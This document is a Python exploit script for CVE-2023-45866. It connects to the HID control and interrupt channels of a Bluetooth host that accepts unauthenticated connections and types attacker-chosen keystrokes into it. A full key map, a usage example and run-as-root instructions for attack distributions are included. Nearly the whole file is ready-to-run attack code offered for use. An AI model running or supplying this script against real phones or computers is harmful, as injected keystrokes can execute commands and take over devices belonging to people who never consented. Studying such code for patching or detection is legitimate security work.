#!/usr/bin/env python3
"""CVE-2023-45866 - unauthenticated Bluetooth HID keyboard injection.

Connect to the HID Control (PSM 0x11) and Interrupt (PSM 0x13) L2CAP channels of
a Bluetooth HID host that accepts unauthenticated connections (BlueZ < 5.71 with
ClassicBondedOnly=false, Android 11-14, Windows, macOS/iOS), then send boot
keyboard reports. Run as root on Linux / NetHunter / Kali chroot:

    python3 hid_inject.py --target AA:BB:CC:DD:EE:FF --text "id"
"""
import argparse
import socket
import sys
import time

PSM_CONTROL = 0x11
PSM_INTERRUPT = 0x13
SHIFT = 0x02

# US layout: char -> (modifier, HID keycode)
KEY = {
    'a': (0, 0x04), 'b': (0, 0x05), 'c': (0, 0x06), 'd': (0, 0x07), 'e': (0, 0x08),
    'f': (0, 0x09), 'g': (0, 0x0a), 'h': (0, 0x0b), 'i': (0, 0x0c), 'j': (0, 0x0d),
    'k': (0, 0x0e), 'l': (0, 0x0f), 'm': (0, 0x10), 'n': (0, 0x11), 'o': (0, 0x12),
    'p': (0, 0x13), 'q': (0, 0x14), 'r': (0, 0x15), 's': (0, 0x16), 't': (0, 0x17),
    'u': (0, 0x18), 'v': (0, 0x19), 'w': (0, 0x1a), 'x': (0, 0x1b), 'y': (0, 0x1c),
    'z': (0, 0x1d),
    '1': (0, 0x1e), '2': (0, 0x1f), '3': (0, 0x20), '4': (0, 0x21), '5': (0, 0x22),
    '6': (0, 0x23), '7': (0, 0x24), '8': (0, 0x25), '9': (0, 0x26), '0': (0, 0x27),
    ' ': (0, 0x2c), '\n': (0, 0x28), '\t': (0, 0x2b),
    '-': (0, 0x2d), '_': (SHIFT, 0x2d), '=': (0, 0x2e), '+': (SHIFT, 0x2e),
    '[': (0, 0x2f), '{': (SHIFT, 0x2f), ']': (0, 0x30), '}': (SHIFT, 0x30),
    '\\': (0, 0x31), '|': (SHIFT, 0x31), ';': (0, 0x33), ':': (SHIFT, 0x33),
    "'": (0, 0x34), '"': (SHIFT, 0x34), '`': (0, 0x35), '~': (SHIFT, 0x35),
    ',': (0, 0x36), '<': (SHIFT, 0x36), '.': (0, 0x37), '>': (SHIFT, 0x37),
    '/': (0, 0x38), '?': (SHIFT, 0x38),
    '!': (SHIFT, 0x1e), '@': (SHIFT, 0x1f), '#': (SHIFT, 0x20), '$': (SHIFT, 0x21),
    '%': (SHIFT, 0x22), '^': (SHIFT, 0x23), '&': (SHIFT, 0x24), '*': (SHIFT, 0x25),
    '(': (SHIFT, 0x26), ')': (SHIFT, 0x27),
}


def connect(addr, psm):
    """Open an L2CAP (SEQPACKET) connection to addr:psm."""
    s = socket.socket(socket.AF_BLUETOOTH, socket.SOCK_SEQPACKET, socket.BTPROTO_L2CAP)
    s.settimeout(8)
    s.connect((addr, psm))
    return s


def main():
    ap = argparse.ArgumentParser(description="CVE-2023-45866 HID keystroke injection")
    ap.add_argument("--target", "-t", required=True, help="target Bluetooth MAC")
    ap.add_argument("--text", "-x", default="id\n", help="text to type")
    ap.add_argument("--delay", type=float, default=0.04, help="delay between keys")
    a = ap.parse_args()

    try:
        ctrl = connect(a.target, PSM_CONTROL)
        print("[+] HID control channel connected (PSM 0x11)")
    except OSError as e:
        print("[-] no HID control channel (PSM 0x11): %s" % e)
        return 1
    try:
        intr = connect(a.target, PSM_INTERRUPT)
        print("[+] HID interrupt channel connected (PSM 0x13)")
    except OSError as e:
        print("[-] no HID interrupt channel (PSM 0x13): %s" % e)
        ctrl.close()
        return 1

    sent = 0
    try:
        for ch in a.text:
            if ch in KEY:
                m, k = KEY[ch]
            elif ch.isupper() and ch.lower() in KEY:
                m, k = KEY[ch.lower()]
                m |= SHIFT
            else:
                continue
            intr.send(bytes([m, 0, k, 0, 0, 0, 0, 0]))
            time.sleep(a.delay)
            intr.send(bytes(8))
            time.sleep(a.delay)
            sent += 1
    except OSError as e:
        print("[-] send failed after %d keys: %s" % (sent, e))
        intr.close()
        ctrl.close()
        return 2

    print("[+] sent %d key strokes to %s" % (sent, a.target))
    intr.close()
    ctrl.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
